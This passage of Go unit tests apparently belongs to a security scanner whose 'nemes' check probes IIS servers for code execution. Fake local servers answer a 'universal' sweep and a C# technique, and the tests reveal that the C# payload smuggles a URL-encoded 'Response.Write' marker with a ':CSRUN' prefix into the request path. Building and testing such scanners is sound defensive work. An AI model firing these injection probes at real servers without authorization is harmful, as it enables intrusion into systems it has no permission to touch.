	defer func() { args.Output = savedOut; args.Full = savedFull }()

	nemesIISAuto("http://"+addr+"/x/", &httpStats{})
	got := atomic.LoadInt32(&hits)
	// Full sweep: nemesDefaultCandidates() + 6 csharp. Both grow when the lists grow,
	// so assert the lower bound (universal full > 10) + csharp 6.
	if int(got) < len(nemesDefaultCandidates())+6 {
		t.Errorf("--full request count = %d, want >= %d (full universal + 6 csharp)", got, len(nemesDefaultCandidates())+6)
	}
}

func TestNemesIISAutoHitsCSharpWhenUniversalMisses(t *testing.T) {
	// Fake server: only answers vulnerable for csharp requests (the ones carrying
	// the :CSRUN prefix in the URL). Universal requests return 404.
	addr, stop := startNemesFakeServer(t, func(req string, _ map[string]string) (string, string, string, bool) {
		if strings.Contains(req, ":CSRUN") {
			// Reflect the C# marker to pass detection.
			m := regexp.MustCompile(`Response\.Write\(%2522([a-z0-9]+)%2522\)`).FindStringSubmatch(req)
			if m != nil {
				return "200 OK", "", m[1], false
			}
		}
		return "404 Not Found", "", "", false
	})
	defer stop()
	savedOut := args.Output
	args.Output = "json"
	savedFull := args.Full
	args.Full = false
	nemesAutoMu.Lock()
	nemesAutoDone = map[string]bool{}
	nemesAutoMu.Unlock()
	defer func() { args.Output = savedOut; args.Full = savedFull }()

	// Capture JSON output.
	var buf strings.Builder
	oldW := outputWriter
	outputWriter = &buf
	defer func() { outputWriter = oldW }()

	nemesIISAuto("http://"+addr+"/x/", &httpStats{})
	if !strings.Contains(buf.String(), `"technique":"csharp"`) || !strings.Contains(buf.String(), `"vulnerable":true`) {
		t.Errorf("expected csharp hit JSON; got:\n%s", buf.String())
	}
}

func TestNemesCheckAutoSweepsUniversalThenCSharp(t *testing.T) {
	// Fake vuln server: never answers for universal, always answers for csharp.
	// nemesCheckAuto should try universal first (full list), get nothing, then
	// move to csharp and return the hit.
	var universalHits, csharpHits int32
	addr, stop := startNemesFakeServer(t, func(req string, _ map[string]string) (string, string, string, bool) {
		if strings.Contains(req, ":CSRUN") {
			atomic.AddInt32(&csharpHits, 1)
			if m := regexp.MustCompile(`Response\.Write\(%2522([a-z0-9]+)%2522\)`).FindStringSubmatch(req); m != nil {
				return "200 OK", "", m[1], false
			}
		}
		atomic.AddInt32(&universalHits, 1)
		return "404 Not Found", "", "", false
	})
	defer stop()

	// Standalone uses the FULL candidate list (not the --auto head). Sanity: that
	// should be > 50 universal requests before csharp kicks in.
	base := nemesOptions{basePath: "/", dots: 8, maxSegment: 260}
	res, tech := nemesCheckAuto(&httpStats{}, "http://"+addr+"/", base)
	if !res.vulnerable || tech != "csharp" {
		t.Fatalf("expected csharp hit, got tech=%q vuln=%v", tech, res.vulnerable)
	}
	if int(atomic.LoadInt32(&universalHits)) < 10 {
		t.Errorf("universal phase barely ran: %d requests", universalHits)
	}
	if atomic.LoadInt32(&csharpHits) < 1 {
		t.Errorf("csharp phase never ran: %d requests", csharpHits)
	}
}

func TestNemesCheckAutoReturnsEmptyTechniqueWhenMiss(t *testing.T) {
	addr, stop := startNemesFakeServer(t, func(_ string, _ map[string]string) (string, string, string, bool) {
		return "404 Not Found", "", "", false
	})
	defer stop()
	base := nemesOptions{basePath: "/", dots: 8, maxSegment: 260}
	res, tech := nemesCheckAuto(&httpStats{}, "http://"+addr+"/", base)
	if res.vulnerable {
		t.Fatal("not vulnerable, should return false")
	}
	if tech != "" {
		t.Errorf("miss should give empty technique, got %q", tech)
	}
}
